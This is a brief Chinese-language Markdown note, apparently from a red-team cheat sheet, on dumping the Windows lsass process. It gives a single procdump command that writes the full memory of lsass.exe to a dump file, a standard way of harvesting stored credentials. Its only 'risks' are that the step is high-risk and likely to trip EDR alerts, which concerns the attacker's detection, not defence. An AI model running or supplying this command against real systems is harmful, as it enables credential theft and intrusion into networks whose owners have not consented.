# 导出 lsass 进程

## 方法
```cmd
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

## 风险
- 高风险操作
- 易被 EDR 告警